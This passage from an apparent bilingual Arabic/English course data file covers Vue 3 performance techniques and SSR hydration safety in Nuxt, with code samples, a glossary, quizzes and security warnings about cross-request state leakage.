            "Render the selected tool via `<component :is=\"activeComponent\" />` without ever interpolating user input into `import()`.",
          ],
        },
        hint: {
          ar: "عرّف كائنات `defineAsyncComponent` خارج `computed` (على مستوى الوحدة أو في ثابت) حتى لا يعيد Vue إنشاء مكوّن غير متزامن جديد في كل تحديث.",
          en: "Define the `defineAsyncComponent` wrappers once in a static constant rather than inside a `computed` so Vue does not recreate the async wrapper on every render.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { computed, defineAsyncComponent, ref, type Component } from "vue";
import PanelSpinner from "@/components/PanelSpinner.vue";
import PanelError from "@/components/PanelError.vue";

type ToolKey = "chart" | "table" | "export";

function createLazyTool(loader: () => Promise<Component>): Component {
  return defineAsyncComponent({
    loader,
    loadingComponent: PanelSpinner,
    errorComponent: PanelError,
    delay: 200,
    timeout: 10000,
  });
}

// Static allowlist: Vite splits each tool into an independent chunk safely
const TOOL_COMPONENTS: Record<ToolKey, Component> = {
  chart: createLazyTool(() => import("@/components/tools/ChartTool.vue")),
  table: createLazyTool(() => import("@/components/tools/DataGridTool.vue")),
  export: createLazyTool(() => import("@/components/tools/PdfExportTool.vue")),
};

const activeTool = ref<ToolKey>("chart");
const activeComponent = computed(() => TOOL_COMPONENTS[activeTool.value]);
</script>

<template>
  <section>
    <nav aria-label="Workspace tools">
      <button type="button" @click="activeTool = 'chart'">Chart</button>
      <button type="button" @click="activeTool = 'table'">Table</button>
      <button type="button" @click="activeTool = 'export'">Export</button>
    </nav>
    <component :is="activeComponent" />
  </section>
</template>`,
          explanation: {
            ar: "تحقق الخريطة الثابتة `TOOL_COMPONENTS` تقسيمًا نظيفًا للحزم مع Vite وتمنع أي تحميل ديناميكي عشوائي، كما تتجنب إعادة إنشاء غلاف المكوّن غير المتزامن عند إعادة التصيير.",
            en: "The static `TOOL_COMPONENTS` allowlist lets Vite statically analyze and split each chunk cleanly while avoiding dynamic-import injection and redundant wrapper recreation.",
          },
        },
      },
    ],
    takeawaysAr: [
      "قِس الأداء أولًا على نسخة إنتاج عبر Vue DevTools Timeline وChrome Performance قبل كتابة أي تحسين.",
      "قسّم المسارات والمكوّنات الثقيلة باستخدام `() => import(...)` و`defineAsyncComponent` لتقليص الحزمة الابتدائية.",
      "استعمل `shallowRef` و`shallowReactive` و`markRaw` مع مجموعات البيانات الكبيرة الثابتة وكائنات المكتبات الخارجية لتفادي تكلفة الـ Proxy العميق.",
      "اضبط استقرار الخصائص (Props Stability) قبل اللجوء إلى `v-memo`، واستعمل `v-once` فقط للشجيرات الثابتة نهائيًا.",
      "عند تجاوز مئات أو آلاف الصفوف في الـ DOM، اعتمد التصيير الافتراضي (List Virtualization) بالتوازي مع ترقيم صارم على الخادم.",
    ],
    takeawaysEn: [
      "Always measure on a production build with Vue DevTools Timeline and Chrome Performance before optimizing.",
      "Use route-level lazy imports and `defineAsyncComponent` to keep heavy widgets out of the initial JS payload.",
      "Prefer `shallowRef`, `shallowReactive`, and `markRaw` for large read-only datasets and third-party class instances.",
      "Fix props stability before reaching for `v-memo`, and reserve `v-once` for truly static subtrees.",
      "Use list virtualization for thousands of scrollable rows, paired with server-side pagination and strict API limits.",
    ],
    glossary: [
      {
        term: "`shallowRef`",
        definition: {
          ar: "نسخة خفيفة من `ref` تتتبع إعادة إسناد `.value` فقط دون تحويل الخصائص المتداخلة إلى كائنات Proxy تفاعلية.",
          en: "A shallow variant of `ref` that tracks only `.value` reassignment without deeply proxying nested properties.",
        },
      },
      {
        term: "`v-memo`",
        definition: {
          ar: "توجيه يحفظ شجرة فرعية من القالب ولا يعيد تصييرها إلا عند تغيّر إحدى القيم المحددة في مصفوفة التبعيات.",
          en: "A directive that memoizes a template subtree and skips Virtual DOM diffing unless a value in its dependency array changes.",
        },
      },
      {
        term: "`defineAsyncComponent`",
        definition: {
          ar: "دالة في Vue 3 لتحميل مكوّن بشكل كسول عند الطلب مع دعم حالات التحميل والخطأ والمهلة الزمنية.",
          en: "A Vue 3 helper that lazily loads a component chunk on demand with built-in loading, error, delay, and timeout options.",
        },
      },
      {
        term: "Props Stability",
        definition: {
          ar: "تصميم خصائص المكوّن الابن بحيث لا تتغير قيمتها إلا عندما يحتاج ذلك الابن فعلًا إلى إعادة التصيير.",
          en: "Designing child component props so their values remain unchanged unless that specific child actually needs to re-render.",
        },
      },
      {
        term: "List Virtualization",
        definition: {
          ar: "تقنية تصيّر في الـ DOM فقط العناصر الظاهرة ضمن نافذة التمرير مع هامش أمان صغير لتفادي اختناق المتصفح بالقوائم الضخمة.",
          en: "A windowing technique that mounts only the rows visible inside the scroll viewport plus a small overscan buffer.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { computed, defineAsyncComponent, ref, shallowRef } from "vue";

interface MetricRow {
  readonly id: number;
  readonly label: string;
  readonly latencyMs: number;
}

const HeavyInspectorModal = defineAsyncComponent({
  loader: () => import("@/components/HeavyInspectorModal.vue"),
  delay: 150,
  timeout: 8000,
});

// Shallow ref avoids deep Proxy overhead on large immutable snapshots
const rows = shallowRef<readonly MetricRow[]>(
  Array.from({ length: 2000 }, (_, i) => ({
    id: i + 1,
    label: \`Endpoint /\${i + 1}\`,
    latencyMs: 12 + (i % 90),
  })),
);

const selectedId = ref<number | null>(null);
const filterText = ref("");
const inspectorOpen = ref(false);

const visibleRows = computed(() => {
  const q = filterText.value.trim().toLowerCase();
  return q ? rows.value.filter((r) => r.label.toLowerCase().includes(q)) : rows.value;
});
</script>

<template>
  <section class="perf-dashboard">
    <header v-once>
      <h1>Latency Monitor</h1>
      <p>Profile in production mode before applying v-memo.</p>
    </header>

    <input v-model="filterText" type="search" placeholder="Filter endpoints..." />
    <button type="button" @click="inspectorOpen = true">Open Inspector</button>

    <ul>
      <li
        v-for="row in visibleRows"
        :key="row.id"
        v-memo="[row.id === selectedId, row.latencyMs]"
        :class="{ active: row.id === selectedId }"
        @click="selectedId = row.id"
      >
        {{ row.label }} — {{ row.latencyMs }}ms
      </li>
    </ul>

    <HeavyInspectorModal v-if="inspectorOpen" :selected-id="selectedId" @close="inspectorOpen = false" />
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "ما الخطوة الأولى الصحيحة هندسيًا عند ملاحظة بطء في شاشة Vue 3 قبل تعديل الشيفرة؟",
        questionEn:
          "What is the correct first engineering step when a Vue 3 screen feels sluggish before changing any code?",
        optionsAr: [
          "إضافة `v-memo` على كل عنصر `v-for` في التطبيق فورًا",
          "تحويل كل `ref` إلى `shallowRef` في جميع المكوّنات",
          "قياس الأداء على نسخة إنتاج باستخدام Vue DevTools Timeline وChrome Performance لتحديد عنق الزجاجة الحقيقي",
          "تعطيل TypeScript لأن فحص الأنواع يبطئ المتصفح وقت التشغيل",
        ],
        optionsEn: [
          "Add `v-memo` to every `v-for` loop across the entire application immediately",
          "Convert every `ref` in the codebase to `shallowRef`",
          "Profile a production build with Vue DevTools Timeline and Chrome Performance to isolate the real bottleneck",
          "Disable TypeScript because type checking slows down runtime execution",
        ],
        answer: 2,
        explanationAr:
          "القاعدة الذهبية هي القياس على نسخة إنتاج (بدون عبء تحذيرات التطوير) لتحديد هل المشكلة في حجم الحزمة أم التفاعلية أم تخطيط الـ DOM قبل تطبيق أي تحسين مستهدف.",
        explanationEn:
          "Always profile a production build first—without dev-mode warning overhead—to identify whether the bottleneck is bundle size, reactivity, or DOM layout before applying targeted optimizations.",
      },
      {
        questionAr:
          "لماذا يحسّن `shallowRef` الأداء عند تخزين مصفوفة كبيرة من 5,000 سجل قراءة فقط قادمة من الـ API؟",
        questionEn:
          "Why does `shallowRef` improve performance when storing a 5,000-row read-only API snapshot?",
        optionsAr: [
          "لأنه يتتبع إعادة إسناد `.value` فقط دون تغليف الكائنات المتداخلة بـ Proxy عميق",
          "لأنه ينقل المصفوفة تلقائيًا إلى Web Worker في الخلفية",
          "لأنه يحذف العناصر غير الظاهرة في نافذة التمرير تلقائيًا",
          "لأنه يضغط بيانات JSON داخل الـ localStorage",
        ],
        optionsEn: [
          "It tracks only `.value` reassignment and avoids creating deep Proxy wrappers for nested objects",
          "It automatically moves the array onto a background Web Worker",
          "It automatically virtualizes off-screen DOM rows",
          "It compresses the JSON payload into `localStorage`",
        ],
        answer: 0,
        explanationAr:
          "`shallowRef` يكتفي بمراقبة تبديل المرجع `.value` نفسه، ما يوفر ذاكرة ووقت معالج كبيرين عند التعامل مع بيانات تُستبدل بالكامل ولا تُعدَّل داخليًا.",
        explanationEn:
          "`shallowRef` only reacts to `.value` replacement, avoiding deep Proxy allocation across thousands of nested objects when data is replaced immutably.",
      },
      {
        questionAr:
          "في قائمة من 500 مكوّن ابن `RowItem`، ما الأسلوب الأفضل لضمان استقرار الخصائص (Props Stability) عند تحديد صف واحد؟",
        questionEn:
          "In a list of 500 `RowItem` children, what is the cleanest way to preserve props stability when selecting a single row?",
        optionsAr: [
          "تمرير `:selected-id=\"selectedId\"` إلى جميع الـ 500 ابن",
          "تمرير `:is-selected=\"item.id === selectedId\"` بحيث تتغير الخاصية المنطقية في صفين فقط",
          "وضع `v-once` على قائمة `v-for` بالكامل",
          "تغيير `:key` لجميع الصفوف عند كل نقرة",
        ],
        optionsEn: [
          "Pass `:selected-id=\"selectedId\"` to all 500 child rows",
          "Pass `:is-selected=\"item.id === selectedId\"` so the boolean prop changes on at most two rows",
          "Apply `v-once` to the entire `v-for` list",
          "Change `:key` on every row on each click",
        ],
        answer: 1,
        explanationAr:
          "تمرير القيمة المنطقية `:is-selected` يثبّت الخصائص لـ 498 صفًا فلا يُعيد Vue تصيير سوى الصف الذي أُلغي تحديده والصف الجديد.",
        explanationEn:
          "Passing `:is-selected` keeps the prop identical on 498 rows so Vue only re-renders the previously selected row and the newly selected row.",
      },
      {
        questionAr:
          "ما المخاطرة الأساسية عند استخدام `v-memo=\"[item.id === selectedId]\"` على صف يعرض أيضًا `item.status` القابل للتغيّر؟",
        questionEn:
          "What bug occurs if you put `v-memo=\"[item.id === selectedId]\"` on a row that also renders a mutable `item.status`?",
        optionsAr: [
          "يتعطل المصرّف ويرفض بناء المشروع",
          "يُعاد تصيير جميع الصفوف مرتين في كل إطار",
          "يتجاهل Vue تغيّر `item.status` ويعرض قيمة قديمة (Stale UI) لأن `item.status` غير مدرج في مصفوفة التبعيات",
          "يُحذف العنصر من الـ DOM تلقائيًا عند تحديث حالته",
        ],
        optionsEn: [
          "The compiler fails the production build",
          "Every row re-renders twice per animation frame",
          "Vue skips updating the row when `item.status` changes, displaying stale UI because `item.status` was omitted from the memo array",
          "Vue unmounts the row from the DOM whenever its status mutates",
        ],
        answer: 2,
        explanationAr:
          "`v-memo` يعتمد حرفيًا على مصفوفة التبعيات الممرّرة له؛ أي قيمة ديناميكية غير مدرجة في المصفوفة لن تؤدي لتحديث الشجرة المحفوظة عند تغيّرها.",
        explanationEn:
          "`v-memo` skips diffing whenever all listed dependencies remain equal; omitting a displayed reactive value causes stale UI when that value changes.",
      },
    ],
  },
  {
    slug: "vue-ssr-nuxt-hydration",
    titleAr: "التصيير على الخادم `SSR` و`Nuxt` وتفادي أخطاء `Hydration`",
    titleEn: "Server-Side Rendering (`SSR`), Nuxt, and hydration safety",
    summaryAr:
      "فهم معماري عميق لدورة التصيير على الخادم (SSR) وتطبيقات Nuxt مع Vue 3.5+: كيف يولّد الخادم HTML أوليًا ثم يفعّله المتصفح بعملية الإماهة (Hydration)، والتمييز بين الخطافات المشتركة وخطافات المتصفح فقط (`onMounted`)، وتفادي عدم تطابق الإماهة الناتج عن `Date.now()` و`window` والمناطق الزمنية باستخدام `<ClientOnly>` و`useId()`، مع التركيز الصارم على منع تسريب الحالة عبر الطلبات (Cross-Request State Pollution).",
    summaryEn:
      "A deep architectural guide to Vue 3.5+ Server-Side Rendering (SSR) and Nuxt: the server render vs client hydration lifecycle, browser-only hooks (`onMounted`, `import.meta.client`), preventing hydration mismatches from `Date.now()`, `Math.random()`, `window`, and locales using `<ClientOnly>` and `useId()`, and preventing catastrophic cross-request state pollution by creating fresh app, router, and Pinia instances per request.",
    duration: "110 دقيقة",
    source: "https://vuejs.org/guide/scaling-up/ssr.html",
    prerequisitesAr: [
      "فهم دورة حياة مكوّنات Vue 3 (`setup` و`onMounted` و`onUnmounted`) وإدارة الحالة عبر Pinia.",
      "إلمام بأساسيات HTTP وNode.js وبنية تطبيقات الصفحة الواحدة (SPA) مقارنة بالصفحات المُصيّرة على الخادم.",
    ],
    prerequisitesEn: [
      "Solid understanding of Vue 3 component lifecycle hooks (`setup`, `onMounted`, `onUnmounted`) and Pinia state management.",
      "Familiarity with HTTP request/response lifecycles, Node.js servers, and SPA vs server-rendered delivery.",
    ],
    objectivesAr: [
      "شرح دورة التصيير على الخادم (`createSSRApp` و`renderToString`) وكيف تحوّل عملية Hydration الـ HTML الساكن إلى تطبيق Vue تفاعلي.",
      "التمييز الدقيق بين الشيفرة التي تعمل في الخادم والمتصفح (Universal Code) والخطافات التي تعمل في المتصفح فقط (`onMounted` و`onUpdated`).",
      "تشخيص ومنع أخطاء عدم تطابق الإماهة (Hydration Mismatch) الناتجة عن `Date.now()` و`Math.random()` و`window` وتنسيق التواريخ المحلي عبر `<ClientOnly>` و`useId()`.",
      "منع ثغرة تلوث الحالة عبر الطلبات (Cross-Request State Pollution) عبر إنشاء مثيل جديد من التطبيق والموجّه وPinia لكل طلب HTTP.",
      "فهم كيف يبسّط Nuxt جلب البيانات المتماثل (`useFetch`/`useAsyncData`) وتسلسل الحالة الآمن من الخادم إلى المتصفح.",
    ],
    objectivesEn: [
      "Explain the SSR lifecycle (`createSSRApp`, `renderToString`) and how client-side hydration attaches reactivity and event listeners to server HTML.",
      "Distinguish universal setup code from browser-only lifecycle hooks (`onMounted`, `onUpdated`) and platform guards.",
      "Diagnose and eliminate hydration mismatches caused by `Date.now()`, `Math.random()`, `window`, or locale differences using `<ClientOnly>` and Vue 3.5's `useId()`.",
      "Eliminate cross-request state pollution by instantiating a fresh Vue app, router, and Pinia store per incoming HTTP request.",
      "Understand how Nuxt coordinates isomorphic data fetching (`useFetch`/`useAsyncData`) and safe SSR payload serialization.",
    ],
    explanationAr: [
      "في تطبيق SPA التقليدي، يرسل الخادم ملف `index.html` شبه فارغ فتبقى الشاشة بيضاء حتى ينزّل المتصفح حزم JavaScript وينفّذها ويجلب البيانات. أما في **التصيير على الخادم (Server-Side Rendering — SSR)**، فيشغّل خادم Node.js شيفرة Vue لكل طلب وارد، ويجلب البيانات اللازمة، ويولّد سلسلة HTML مكتملة عبر `renderToString` يرسلها فورًا للمتصفح. هذا يمنح المستخدم عرضًا فوريًا للمحتوى (Time-to-Content أسرع) ويحسّن فهرسة محركات البحث (SEO) ومعاينات الشبكات الاجتماعية.",
      "بعد وصول الـ HTML إلى المتصفح، يقوم Vue بعملية تُسمى **الإماهة (Hydration)** عبر `createSSRApp(App).mount('#app')`: بدل مسح عناصر الـ DOM الموجودة وإعادة بنائها، يمشي Vue على الشجرة الافتراضية ويطابقها عقدة بعقدة مع الـ HTML القادم من الخادم، ليربط مستمعي الأحداث (`@click`) والتفاعلية بها. إذا اختلف ناتج التصيير الأول في المتصفح عن الـ HTML المُرسل من الخادم — ولو بفارق نص أو سمة — يحدث **عدم تطابق الإماهة (Hydration Mismatch)**، ما يسبّب وميضًا بصريًا أو أخطاء في ربط الأحداث وتدهورًا حادًا في الأداء.",
      "تتكرر أخطاء Hydration لأسباب معروفة يمكن ضبطها بسهولة: قراءة قيم غير حتمية أثناء التصيير الأول مثل `Date.now()` أو `Math.random()`، أو الاعتماد على واجهات المتصفح غير الموجودة في Node.js مثل `window` و`document` و`localStorage`، أو تنسيق تواريخ بـ `toLocaleString()` دون تحديد منطقة زمنية ولغة موحّدة بين الخادم والعميل، أو كتابة HTML غير صالح هيكليًا (مثل وضع `<div>` داخل `<p>`) فيقوم المتصفح بإصلاحه تلقائيًا قبل أن يراه Vue.",
      "لكن أخطر مأزق في SSR على الإطلاق ليس خطأ Hydration بصريًا، بل **تلوّث الحالة عبر الطلبات (Cross-Request State Pollution — CSRP)**. في المتصفح يملك كل مستخدم تبويبه وذاكرته المستقلة؛ أما على خادم SSR فعملية Node.js واحدة تخدم مئات المستخدمين المتزامنين داخل نفس الذاكرة! إذا عرّفت `const user = ref(null)` أو مثيل Pinia على مستوى الوحدة (Module Singleton)، فستتسرّب بيانات المستخدم (أ) وحالته الخاصة مباشرةً إلى صفحة HTML التي يتلقاها المستخدم (ب). لذلك يجب أن ينشئ كل طلب HTTP مثيله المعزول من التطبيق والموجّه وPinia.",
    ],
    explanationEn: [
      "In a client-only SPA, the server returns a nearly empty `index.html` shell, delaying visible content until JavaScript downloads, executes, and fetches API data. With **Server-Side Rendering (SSR)**, a server runtime executes Vue components for each incoming request, awaits required data, and serializes full HTML via `renderToString`. Users see content faster (stronger FCP/LCP) and search crawlers or link unfurlers read complete markup immediately.",
      "Once the browser receives that HTML, Vue runs **Hydration** via `createSSRApp(App).mount('#app')`: rather than discarding and recreating DOM nodes, Vue walks the existing server-rendered DOM alongside its Virtual DOM to attach reactivity and event listeners in place. Whenever the client's first render diverges from the server HTML—even by a single text node or attribute—Vue raises a **Hydration Mismatch**, risking broken event bindings, layout flicker, or expensive full-tree bailouts.",
      "Hydration mismatches stem from predictable culprits: nondeterministic values evaluated during initial render (`Date.now()`, `Math.random()`), browser-only globals (`window`, `localStorage`), locale/timezone differences in `toLocaleString()`, or invalid HTML nesting (such as a `<div>` inside `<p>`) that the browser's HTML parser silently auto-corrects before Vue hydrates.",
      "Yet the most critical SSR hazard is **Cross-Request State Pollution (CSRP)**. In a browser, each visitor gets an isolated tab and memory space; on an SSR server, a single Node.js process serves concurrent requests from different users in shared module memory. Any module-level singleton `ref`, `reactive`, router, or Pinia store can leak User A's private profile or session data into User B's HTML response. Every request must construct a fresh, isolated app, router, and store instance.",
    ],
    sections: [
      {
        title: {
          ar: "دورة طلب SSR وعزل المثيل لكل طلب (منع Cross-Request State Pollution)",
          en: "SSR request lifecycle and per-request isolation (preventing state pollution)",
        },
        paragraphs: {
          ar: [
            "في تطبيق SSR (سواء ببناء مخصّص باستخدام Vite + Express أو عبر Nuxt)، نصدّر دالة مصنع `createApp()` بدل تصدير مثيل جاهز واحد. عند وصول كل طلب HTTP إلى الخادم، يستدعي المعالج `createApp()` لينشئ تطبيق Vue جديدًا بـ `createSSRApp`، وموجّهًا جديدًا بـ `createMemoryHistory()`، ومثيل Pinia جديدًا بـ `createPinia()`، ثم يصرّف الطلب ويعيد HTML مع الحالة المسلسلة فقط لذلك الطلب، وبعدها يُحرّر جامع المهملات تلك المثيلات.",
            "انتبه إلى أن الخطافات `setup()` و`onServerPrefetch()` تعمل على الخادم، بينما **لا تُستدعى `onMounted()` ولا `onBeforeMount()` ولا `onUpdated()` أبدًا على الخادم**؛ لذلك فهي المكان الطبيعي لأي شيفرة تعتمد على الـ DOM أو `window` أو اشتراكات WebSocket.",
          ],
          en: [
            "In SSR architectures (both custom Vite SSR servers and Nuxt under the hood), your entry module exports a factory function `createApp()` instead of a singleton app instance. On every incoming HTTP request, the server invokes `createApp()` to allocate a brand-new `createSSRApp`, a memory-backed router (`createMemoryHistory()`), and an isolated `createPinia()` store, renders the request to HTML, and lets garbage collection reclaim the instances.",
            "Remember the lifecycle split: `setup()` and `onServerPrefetch()` execute on the server, whereas `onMounted()`, `onBeforeMount()`, `onUpdated()`, and `onUnmounted()` **only run in the browser**. Placing DOM queries, timers, or WebSocket clients inside `onMounted()` keeps server rendering pure and leak-free.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `// src/app.ts — Per-request factory (NEVER export module-level singleton instances)
import { createSSRApp } from "vue";
import { createPinia } from "pinia";
import { createMemoryHistory, createRouter, createWebHistory } from "vue-router";
import App from "./App.vue";
import { routes } from "./router/routes";

export function createApp() {
  const app = createSSRApp(App);
  const pinia = createPinia();
  const router = createRouter({
    history: import.meta.env.SSR ? createMemoryHistory() : createWebHistory(),
    routes,
  });

  app.use(pinia);
  app.use(router);

  return { app, router, pinia };
}

// src/entry-server.ts — Invoked fresh for every incoming HTTP request
import { renderToString } from "vue/server-renderer";

export async function renderRequest(url: string) {
  const { app, router, pinia } = createApp();
  await router.push(url);
  await router.isReady();

  const html = await renderToString(app);
  // Serialize ONLY non-sensitive public hydration state for this request
  const publicState = {
    catalog: pinia.state.value.catalog ?? null,
  };

  return { html, publicState };
}`,
          explanation: {
            ar: "تُنشئ `createApp()` مثيلًا مستقلًا من Vue وPinia وVue Router في كل استدعاء، وتختار `createMemoryHistory()` على الخادم و`createWebHistory()` في المتصفح مع تسلسل الحالة العامة فقط.",
            en: "`createApp()` allocates a fresh Vue app, Pinia instance, and router per request, switching between `createMemoryHistory` and `createWebHistory`, and serializing only non-sensitive hydration state.",
          },
          expectedOutput:
            "Two concurrent HTTP requests receive isolated HTML and state payloads with zero shared reactive references between users.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "تحذير أمني حرج: تلوّث الحالة عبر الطلبات (Cross-Request State Pollution)",
            en: "Critical security warning: Cross-Request State Pollution (CSRP)",
          },
          body: {
            ar: "إنشاء `const currentUser = ref(null)` أو `export const store = createPinia()` في النطاق الأعلى للملف (Module Scope) داخل تطبيق SSR يُعدّ **ثغرة تسريب بيانات جسيمة (Data Breach)**: سيشاهد مستخدم عشوائي اسم وبريد وصلاحيات مستخدم آخر كان طلبه يُعالَج على نفس خادم Node.js! كما يجب **عدم تسلسل أسرار الخادم أو الرموز المميزة (`tokens`) أو مفاتيح الـ API** داخل حمولة الإماهة (`window.__INITIAL_STATE__` أو Nuxt payload) لأنها تُرسل كنص واضح داخل مصدر HTML للصفحة، ويجب تهريب محرف `<` في الـ JSON المسلسل (`</script>`) لمنع هجمات Script Injection.",
            en: "Defining module-level reactive singletons (`const currentUser = ref(null)` or a shared Pinia/router instance) in an SSR server causes **severe cross-user data leakage**: User B can receive User A's private account details in their rendered HTML. Furthermore, **never serialize server secrets, auth tokens, or private internal fields** into the hydration payload (`window.__INITIAL_STATE__` / Nuxt payload)—it is embedded in plaintext inside the HTML—and always use an XSS-safe serializer (e.g., `devalue`) that escapes `</script>` sequences.",
          },
        },
      },
      {
        title: {
          ar: "تفادي أخطاء الإماهة (`Hydration Mismatch`) باستخدام `useId()` و`onMounted`",
          en: "Preventing hydration mismatches with `useId()` and `onMounted`",
        },
        paragraphs: {
          ar: [
            "كل قيمة تتغيّر بين لحظة التصيير على الخادم ولحظة الإماهة في المتصفح تُفسد التطابق: مثال ذلك `new Date().toLocaleTimeString()` (فرق الثواني والمنطقة الزمنية) أو `Math.random()` لتوليد معرّف `id` لعنصر `<input>` وربطه بـ `<label :for>`. في **Vue 3.5+** أُضيف الخطاف المدمج **`useId()`** الذي يولّد معرّفات فريدة وحتمية تمامًا ومتطابقة بين الخادم والمتصفح لحل مشكلة معرّفات الوصولية (ARIA/Labels) جذريًا.",
            "أما البيانات التي لا تتوفر إلا في المتصفح (مثل عرض النافذة `window.innerWidth`، أو تفضيل السمة في `localStorage`، أو الساعة الحية للمستخدم)، فيجب إعطاؤها قيمة أولية ثابتة وحتمية أثناء التصيير الأول، ثم تحديثها داخل `onMounted()` بعد اكتمال الإماهة، أو تمرير طابع زمني موحّد من الخادم وتنسيقه بتحديد `timeZone` و`locale` صراحةً.",
          ],
          en: [
            "Any value that differs between server render time and browser hydration time triggers a mismatch: `Date.now()`, `Math.random()`, `window.innerWidth`, or `toLocaleDateString()` without explicit locale/timezone. **Vue 3.5+** solves accessible form IDs natively with **`useId()`**, which generates deterministic, SSR-stable unique IDs that match identically across server and client.",
            "For genuinely browser-only values (such as live local time, `localStorage` preferences, or viewport dimensions), render a deterministic placeholder during SSR and initial hydration, then populate the live browser value inside `onMounted()`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { onMounted, ref, useId } from "vue";

// Deterministic SSR-safe unique ID introduced in Vue 3.5+
const emailInputId = useId();
const helperTextId = useId();

// Deterministic initial values match server HTML identically
const localClock = ref<string>("—");
const viewportWidth = ref<number | null>(null);

// Runs ONLY in the browser after hydration succeeds
onMounted(() => {
  localClock.value = new Intl.DateTimeFormat("en-GB", {
    hour: "2-digit",
    minute: "2-digit",
  }).format(new Date());
  viewportWidth.value = window.innerWidth;
});
</script>

<template>
  <section class="ssr-safe-card">
    <label :for="emailInputId">Account Email</label>
    <input
      :id="emailInputId"
      type="email"
      :aria-describedby="helperTextId"
      autocomplete="email"
    />
    <p :id="helperTextId">We never share your address.</p>

    <p>Local time: {{ localClock }}</p>
    <p v-if="viewportWidth !== null">Viewport: {{ viewportWidth }}px</p>
  </section>
</template>`,
          explanation: {
            ar: "يولّد `useId()` معرّفات متطابقة في الخادم والعميل لعناصر الإدخال وARIA، بينما يؤجّل `onMounted` قراءة `new Date()` و`window.innerWidth` لما بعد الإماهة.",
            en: "`useId()` guarantees identical server/client IDs for `<label>` and `aria-describedby`, while `onMounted` defers `new Date()` and `window.innerWidth` until hydration completes cleanly.",
          },
          expectedOutput:
            "Zero hydration warnings in the browser console; initial SSR HTML matches client hydration 100%, then updates local time and viewport width post-mount.",
        },
      },
      {
        title: {
          ar: "مكوّن `<ClientOnly>` في Nuxt ومقاومة المكتبات المعتمدة على المتصفح",
          en: "`<ClientOnly>` in Nuxt and isolating browser-only widgets",
        },
        paragraphs: {
          ar: [
            "تعتمد بعض المكوّنات كليًا على واجهات المتصفح (`canvas`, `WebGL`, `ResizeObserver`, مكتبات الخرائط) ولا معنى لتصييرها على الخادم. يوفّر **Nuxt** مكوّن **`<ClientOnly>`** المدمج الذي يتخطّى تصيير محتواه الافتراضي على الخادم ويعرض بدلًا منه فتحة `#fallback` (مثل هيكل تحميل Skeleton) تتطابق مع المرحلة الأولى في المتصفح حتى تُحمَّل الأداة بعد الإماهة.",
            "يمكنك أيضًا بناء مكوّن `ClientOnly.vue` بسيط ومكافئ في أي تطبيق Vue SSR مخصّص باستخدام `ref(false)` يُقلَب إلى `true` داخل `onMounted()`. وفي Vue 3.5+، تتوفر كذلك السمة الانتقائية `data-allow-mismatch` (`text`, `children`, `style`, `class`, `attribute`) لحالات استثنائية جدًا ومقصودة مثل طابع زمني محلي لا يمكن تجنّب اختلافه، لكن الأصل دائمًا إصلاح السبب الجذري وليس كتم التحذير.",
          ],
          en: [
            "Some widgets rely fundamentally on browser APIs (`canvas`, WebGL, interactive maps, `ResizeObserver`) and cannot run on a Node.js server. **Nuxt** provides the built-in **`<ClientOnly>`** component, rendering its `#fallback` slot on the server (and during initial client hydration) before mounting the browser-only default slot on the client.",
            "In a custom Vue SSR setup, you can implement an equivalent `<ClientOnly>` wrapper in 10 lines by flipping an `isMounted` flag inside `onMounted()`. Vue 3.5+ also supports the targeted `data-allow-mismatch` attribute (e.g., `data-allow-mismatch=\"text\"`) for intentional unavoidable mismatches such as client-local timestamps, though fixing the root cause remains the primary best practice.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<!-- components/ClientOnly.vue — Portable equivalent of Nuxt's <ClientOnly> -->
<script setup lang="ts">
import { onMounted, ref } from "vue";

const isMounted = ref(false);

onMounted(() => {
  isMounted.value = true;
});
</script>

<template>
  <slot v-if="isMounted" />
  <slot v-else name="fallback" />
</template>

<!-- Usage inside an SSR page (works identically in Nuxt or custom Vue SSR) -->
<!--
<ClientOnly>
  <InteractiveMapCanvas :center="[24.7136, 46.6753]" />
  <template #fallback>
    <div class="map-skeleton" role="status" aria-busy="true">
      Loading interactive map...
    </div>
  </template>
</ClientOnly>
-->`,
          explanation: {
            ar: "يعرض المكوّن فتحة `#fallback` على الخادم وأثناء الإماهة الأولى، ثم ينتقل بسلاسة لعرض المكوّن المعتمد على المتصفح بعد `onMounted` دون أي تعارض.",
            en: "Renders `#fallback` identically on the server and during initial client hydration, then swaps in the browser-only slot once `onMounted` fires.",
          },
          expectedOutput:
            "Server HTML contains the accessible map skeleton; client hydrates with zero mismatch and mounts InteractiveMapCanvas immediately after.",
        },
        table: {
          title: {
            ar: "مقارنة سلوك الخطافات والواجهات بين الخادم والمتصفح في SSR",
            en: "Lifecycle and API behavior across SSR server vs browser client",
          },
          headers: {
            ar: ["الخطاف / الواجهة", "على الخادم (SSR)", "في المتصفح (Hydration)", "الاستخدام الآمن الموصى به"],
            en: ["Hook / API", "On SSR server", "In browser (Hydration)", "Recommended safe usage"],
          },
          rows: [
            {
              cellsAr: [
                "`<script setup>` / `setup()`",
                "يعمل",
                "يعمل",
                "حالة حتمية خالية من `window` والآثار الجانبية الطويلة (timers)",
              ],
              cellsEn: [
                "`<script setup>` / `setup()`",
                "Runs",
                "Runs",
                "Pure deterministic setup with no `window` access or leaked timers",
              ],
            },
            {
              cellsAr: [
                "`onServerPrefetch()`",
                "يعمل (يُنتظَر قبل HTML)",
                "لا يعمل",
                "جلب بيانات مبدئية في SSR المخصّص (أو `useAsyncData` في Nuxt)",
              ],
              cellsEn: [
                "`onServerPrefetch()`",
                "Runs (awaited before HTML)",
                "Does not run",
                "Server data prefetching in custom SSR (or `useAsyncData` in Nuxt)",
              ],
            },
            {
              cellsAr: [
                "`onMounted()` / `onUnmounted()`",
                "لا يعمل",
                "يعمل",
                "قراءة `window`/`localStorage`، مؤقتات، رسوم `canvas`، واشتراكات",
              ],
              cellsEn: [
                "`onMounted()` / `onUnmounted()`",
                "Does not run",
                "Runs",
                "`window`/`localStorage`, timers, `canvas` widgets, event listeners",
              ],
            },
            {
              cellsAr: [
                "`useId()` (Vue 3.5+)",
                "يعمل (حتمي)",
                "يعمل (مطابق تمامًا)",
                "توليد معرّفات `<label>` و`aria-describedby` المتطابقة في SSR",
              ],
              cellsEn: [
                "`useId()` (Vue 3.5+)",
                "Runs (deterministic)",
